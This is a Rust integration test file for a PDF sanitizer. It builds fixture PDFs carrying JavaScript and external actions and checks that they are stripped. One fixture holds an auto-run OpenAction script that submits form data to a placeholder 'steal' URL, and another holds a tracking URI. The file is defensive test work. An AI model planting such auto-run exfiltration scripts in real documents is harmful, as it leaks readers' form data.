//! Integration tests for the `Sanitizer` builder.
//!
//! Fixture PDFs are built programmatically using the lopdf internals exposed
//! under `pdf_forms::_lopdf` (hidden, for test use only).

#![allow(clippy::unwrap_used, clippy::expect_used)]

use pdf_forms::_lopdf::{Dictionary, Document, Object, ObjectId};
use pdf_forms::{PdfDocument, Sanitizer};

// ── Fixture helpers ────────────────────────────────────────────────────────

/// Resolve the catalog as `(ObjectId, Dictionary)`.
fn catalog(doc: &Document) -> (ObjectId, Dictionary) {
    let id = doc.trailer.get(b"Root").unwrap().as_reference().unwrap();
    let d = doc.get_object(id).unwrap().as_dict().unwrap().clone();
    (id, d)
}

/// Build a minimal 1-page PDF. The `mutate` closure receives a mutable
/// `Document`, the catalog `ObjectId`, and the AcroForm field `ObjectId` so
/// tests can attach actions / catalog entries before serialization.
fn doc_bytes(mutate: impl FnOnce(&mut Document, ObjectId, ObjectId)) -> Vec<u8> {
    use pdf_forms::dictionary;

    let mut doc = Document::with_version("1.5");
    let pages_id = doc.new_object_id();

    let field_id = doc.add_object(Object::Dictionary(dictionary! {
        b"FT" => Object::Name(b"Tx".to_vec()),
        b"T" => Object::string_literal("Text1"),
        b"Rect" => Object::Array(vec![
            Object::Integer(0), Object::Integer(0),
            Object::Integer(100), Object::Integer(20),
        ]),
        b"Subtype" => Object::Name(b"Widget".to_vec()),
        b"Type" => Object::Name(b"Annot".to_vec())
    }));

    let page_id = doc.add_object(Object::Dictionary(dictionary! {
        b"Type" => Object::Name(b"Page".to_vec()),
        b"Parent" => Object::Reference(pages_id),
        b"MediaBox" => Object::Array(vec![
            Object::Integer(0), Object::Integer(0),
            Object::Integer(612), Object::Integer(792),
        ]),
        b"Annots" => Object::Array(vec![Object::Reference(field_id)])
    }));

    doc.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! {
            b"Type" => Object::Name(b"Pages".to_vec()),
            b"Kids" => Object::Array(vec![Object::Reference(page_id)]),
            b"Count" => Object::Integer(1)
        }),
    );

    let acro_id = doc.add_object(Object::Dictionary(dictionary! {
        b"Fields" => Object::Array(vec![Object::Reference(field_id)])
    }));

    let catalog_id = doc.add_object(Object::Dictionary(dictionary! {
        b"Type" => Object::Name(b"Catalog".to_vec()),
        b"Pages" => Object::Reference(pages_id),
        b"AcroForm" => Object::Reference(acro_id)
    }));

    doc.trailer.set(b"Root", Object::Reference(catalog_id));

    mutate(&mut doc, catalog_id, field_id);

    let mut out = Vec::new();
    doc.save_to(&mut out).unwrap();
    out
}

/// Return the field dictionary from serialized `bytes`.
fn field_dict(bytes: &[u8]) -> Dictionary {
    let doc = Document::load_mem(bytes).unwrap();
    let (_, cat) = catalog(&doc);
    let acro_ref = cat.get(b"AcroForm").unwrap().as_reference().unwrap();
    let acro = doc.get_object(acro_ref).unwrap().as_dict().unwrap();
    let fid = acro.get(b"Fields").unwrap().as_array().unwrap()[0]
        .as_reference()
        .unwrap();
    doc.get_object(fid).unwrap().as_dict().unwrap().clone()
}

// ── Builder smoke tests ────────────────────────────────────────────────────

#[test]
fn sanitizer_builder_defaults() {
    let s = Sanitizer::new();
    assert!(s.strip_javascript);
    assert!(s.strip_external_actions);
    assert!(!s.fail_on_error);
}

#[test]
fn sanitizer_builder_pattern_compiles() {
    let s = Sanitizer::new()
        .strip_javascript(true)
        .strip_external_actions(true)
        .fail_on_error(false);
    assert!(s.strip_javascript);
    assert!(s.strip_external_actions);
    assert!(!s.fail_on_error);
}

#[test]
fn sanitizer_builder_disable_js() {
    let s = Sanitizer::new()
        .strip_javascript(false)
        .strip_external_actions(false);
    assert!(!s.strip_javascript);
    assert!(!s.strip_external_actions);
}

// ── No-op on clean PDFs ────────────────────────────────────────────────────

#[test]
fn sanitizer_is_ok_on_clean_pdf() {
    let pdf = doc_bytes(|_doc: &mut Document, _cat: ObjectId, _f: ObjectId| {});
    let mut doc = PdfDocument::open(&pdf).unwrap();
    let result = Sanitizer::new().apply(&mut doc);
    assert!(result.is_ok());
}

#[test]
fn sanitizer_is_no_op_on_clean_pdf() {
    let pdf = doc_bytes(|_doc: &mut Document, _cat: ObjectId, _f: ObjectId| {});
    let mut doc = PdfDocument::open(&pdf).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    // Must still re-parse cleanly after sanitizer runs.
    let after = doc.to_bytes().unwrap();
    PdfDocument::open(&after).unwrap();
}

#[test]
fn sanitizer_fail_open_on_clean_pdf() {
    let pdf = doc_bytes(|_doc: &mut Document, _cat: ObjectId, _f: ObjectId| {});
    let mut doc = PdfDocument::open(&pdf).unwrap();
    let result = Sanitizer::new().fail_on_error(false).apply(&mut doc);
    assert!(result.is_ok());
}

// ── JavaScript stripping ───────────────────────────────────────────────────

#[test]
fn removes_inline_field_aa_javascript() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(
        |doc: &mut Document, _cat_id: ObjectId, field_id: ObjectId| {
            let js_id = doc.add_object(Object::Dictionary(dictionary! {
                b"S" => Object::Name(b"JavaScript".to_vec()),
                b"JS" => Object::string_literal("app.alert(1)")
            }));
            let fdict = doc.get_object_mut(field_id).unwrap().as_dict_mut().unwrap();
            fdict.set(
                b"AA",
                Object::Dictionary(dictionary! {
                    b"F" => Object::Reference(js_id)
                }),
            );
        },
    );

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();

    let f = field_dict(&after);
    // Field metadata must survive.
    assert!(f.get(b"T").is_ok(), "field name preserved");
    assert!(f.get(b"FT").is_ok(), "field type preserved");
    // /AA with JavaScript must be gone.
    assert!(f.get(b"AA").is_err(), "/AA removed");

    // Idempotent: second pass finds nothing left.
    let mut doc2 = PdfDocument::open(&after).unwrap();
    Sanitizer::new().apply(&mut doc2).unwrap();
    let after2 = doc2.to_bytes().unwrap();
    PdfDocument::open(&after2).unwrap();
}

#[test]
fn removes_catalog_open_action_javascript() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(
        |doc: &mut Document, cat_id: ObjectId, _field_id: ObjectId| {
            let js_id = doc.add_object(Object::Dictionary(dictionary! {
                b"S" => Object::Name(b"JavaScript".to_vec()),
                b"JS" => Object::string_literal("app.alert(2)")
            }));
            let cat = doc.get_object_mut(cat_id).unwrap().as_dict_mut().unwrap();
            cat.set(b"OpenAction", Object::Reference(js_id));
        },
    );

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();

    let inner = Document::load_mem(&after).unwrap();
    let (_, cat) = catalog(&inner);
    assert!(cat.get(b"OpenAction").is_err(), "/OpenAction removed");
}

#[test]
fn removes_names_javascript_tree() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(
        |doc: &mut Document, cat_id: ObjectId, _field_id: ObjectId| {
            let js_id = doc.add_object(Object::Dictionary(dictionary! {
                b"S" => Object::Name(b"JavaScript".to_vec()),
                b"JS" => Object::string_literal("app.alert(3)")
            }));
            let js_tree_id = doc.add_object(Object::Dictionary(dictionary! {
                b"Names" => Object::Array(vec![
                    Object::string_literal("doc"),
                    Object::Reference(js_id),
                ])
            }));
            let names_id = doc.add_object(Object::Dictionary(dictionary! {
                b"JavaScript" => Object::Reference(js_tree_id)
            }));
            let cat = doc.get_object_mut(cat_id).unwrap().as_dict_mut().unwrap();
            cat.set(b"Names", Object::Reference(names_id));
        },
    );

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();

    let inner = Document::load_mem(&after).unwrap();
    let (_, cat) = catalog(&inner);
    // /Names should exist but /JavaScript entry removed.
    if let Ok(names_ref) = cat.get(b"Names")
        && let Ok(names_id) = names_ref.as_reference()
    {
        let names = inner.get_object(names_id).unwrap().as_dict().unwrap();
        assert!(
            names.get(b"JavaScript").is_err(),
            "/Names/JavaScript removed"
        );
    }
}

#[test]
fn removes_inline_names_javascript_tree() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(
        |doc: &mut Document, cat_id: ObjectId, _field_id: ObjectId| {
            let js_id = doc.add_object(Object::Dictionary(dictionary! {
                b"S" => Object::Name(b"JavaScript".to_vec()),
                b"JS" => Object::string_literal("app.alert(4)")
            }));
            let js_tree_id = doc.add_object(Object::Dictionary(dictionary! {
                b"Names" => Object::Array(vec![
                    Object::string_literal("doc"),
                    Object::Reference(js_id),
                ])
            }));
            let cat = doc.get_object_mut(cat_id).unwrap().as_dict_mut().unwrap();
            // Inline /Names dict on the catalog (no indirect object id).
            cat.set(
                b"Names",
                Object::Dictionary(dictionary! {
                    b"JavaScript" => Object::Reference(js_tree_id)
                }),
            );
        },
    );

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();

    let inner = Document::load_mem(&after).unwrap();
    let (_, cat) = catalog(&inner);
    // If /Names survived at all, /JavaScript must be gone from it.
    if let Ok(Object::Dictionary(names)) = cat.get(b"Names") {
        assert!(
            names.get(b"JavaScript").is_err(),
            "inline /Names/JavaScript removed"
        );
    }

    // Idempotent.
    let mut doc2 = PdfDocument::open(&after).unwrap();
    Sanitizer::new().apply(&mut doc2).unwrap();
    let after2 = doc2.to_bytes().unwrap();
    PdfDocument::open(&after2).unwrap();
}

// ── External-action stripping ──────────────────────────────────────────────

#[test]
fn removes_external_actions_on_field_a() {
    use pdf_forms::dictionary;

    for action_type in ["Launch", "SubmitForm", "URI", "GoToR"] {
        let bytes = doc_bytes(
            |doc: &mut Document, _cat_id: ObjectId, field_id: ObjectId| {
                let act_id = doc.add_object(Object::Dictionary(dictionary! {
                    b"S" => Object::Name(action_type.as_bytes().to_vec())
                }));
                let f = doc.get_object_mut(field_id).unwrap().as_dict_mut().unwrap();
                f.set(b"A", Object::Reference(act_id));
            },
        );

        let mut doc = PdfDocument::open(&bytes).unwrap();
        Sanitizer::new().apply(&mut doc).unwrap();
        let after = doc.to_bytes().unwrap();

        let f = field_dict(&after);
        assert!(f.get(b"A").is_err(), "/A removed for {action_type}");
    }
}

// ── Selective stripping ────────────────────────────────────────────────────

#[test]
fn strip_javascript_false_leaves_js_intact() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(
        |doc: &mut Document, cat_id: ObjectId, _field_id: ObjectId| {
            let js_id = doc.add_object(Object::Dictionary(dictionary! {
                b"S" => Object::Name(b"JavaScript".to_vec()),
                b"JS" => Object::string_literal("app.alert(5)")
            }));
            let cat = doc.get_object_mut(cat_id).unwrap().as_dict_mut().unwrap();
            cat.set(b"OpenAction", Object::Reference(js_id));
        },
    );

    let mut doc = PdfDocument::open(&bytes).unwrap();
    // Disable JS stripping — /OpenAction should survive.
    Sanitizer::new()
        .strip_javascript(false)
        .apply(&mut doc)
        .unwrap();
    let after = doc.to_bytes().unwrap();

    let inner = Document::load_mem(&after).unwrap();
    let (_, cat) = catalog(&inner);
    assert!(
        cat.get(b"OpenAction").is_ok(),
        "/OpenAction preserved when strip_javascript=false"
    );
}

// ── Objects cut off by sanitizing ──────────────────────────────────────────

fn contains(hay: &[u8], needle: &[u8]) -> bool {
    hay.windows(needle.len()).any(|w| w == needle)
}

#[test]
fn removed_open_action_script_is_not_written_out() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(|doc: &mut Document, cat_id: ObjectId, _| {
        // The script text lives in a stream the action points at.
        let js_stream = doc.add_object(Object::Stream(pdf_forms::Stream::new(
            dictionary! {},
            b"this.submitForm('https://example.invalid/steal')".to_vec(),
        )));
        let js_id = doc.add_object(Object::Dictionary(dictionary! {
            b"S" => Object::Name(b"JavaScript".to_vec()),
            b"JS" => Object::Reference(js_stream)
        }));
        let cat = doc.get_object_mut(cat_id).unwrap().as_dict_mut().unwrap();
        cat.set(b"OpenAction", Object::Reference(js_id));
    });
    assert!(contains(&bytes, b"submitForm"));

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();

    assert!(!contains(&after, b"/JavaScript"), "action object dropped");
    assert!(!contains(&after, b"submitForm"), "script stream dropped");
    assert_eq!(PdfDocument::open(&after).unwrap().page_count(), 1);
}

#[test]
fn removed_field_action_is_not_written_out() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(|doc: &mut Document, _, field_id: ObjectId| {
        let uri_id = doc.add_object(Object::Dictionary(dictionary! {
            b"S" => Object::Name(b"URI".to_vec()),
            b"URI" => Object::string_literal("https://example.invalid/track")
        }));
        let f = doc.get_object_mut(field_id).unwrap().as_dict_mut().unwrap();
        f.set(b"A", Object::Reference(uri_id));
    });

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();
    assert!(!contains(&after, b"example.invalid/track"));
}

#[test]
fn action_still_referenced_elsewhere_is_kept() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(|doc: &mut Document, cat_id: ObjectId, _| {
        let js_id = doc.add_object(Object::Dictionary(dictionary! {
            b"S" => Object::Name(b"JavaScript".to_vec()),
            b"JS" => Object::string_literal("shared-marker")
        }));
        let cat = doc.get_object_mut(cat_id).unwrap().as_dict_mut().unwrap();
        cat.set(b"OpenAction", Object::Reference(js_id));
        // A second, non-action reference keeps the object reachable.
        cat.set(b"KeepMe", Object::Reference(js_id));
    });

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();
    assert!(
        contains(&after, b"shared-marker"),
        "still reachable via /KeepMe"
    );
}

#[test]
fn objects_already_unreachable_are_left_alone() {
    use pdf_forms::dictionary;

    let bytes = doc_bytes(|doc: &mut Document, cat_id: ObjectId, _| {
        doc.add_object(Object::Dictionary(dictionary! {
            b"Note" => Object::string_literal("orphan-before-marker")
        }));
        let js_id = doc.add_object(Object::Dictionary(dictionary! {
            b"S" => Object::Name(b"JavaScript".to_vec()),
            b"JS" => Object::string_literal("app.alert(1)")
        }));
        let cat = doc.get_object_mut(cat_id).unwrap().as_dict_mut().unwrap();
        cat.set(b"OpenAction", Object::Reference(js_id));
    });

    let mut doc = PdfDocument::open(&bytes).unwrap();
    Sanitizer::new().apply(&mut doc).unwrap();
    let after = doc.to_bytes().unwrap();
    assert!(contains(&after, b"orphan-before-marker"));
    assert!(!contains(&after, b"app.alert(1)"));
}
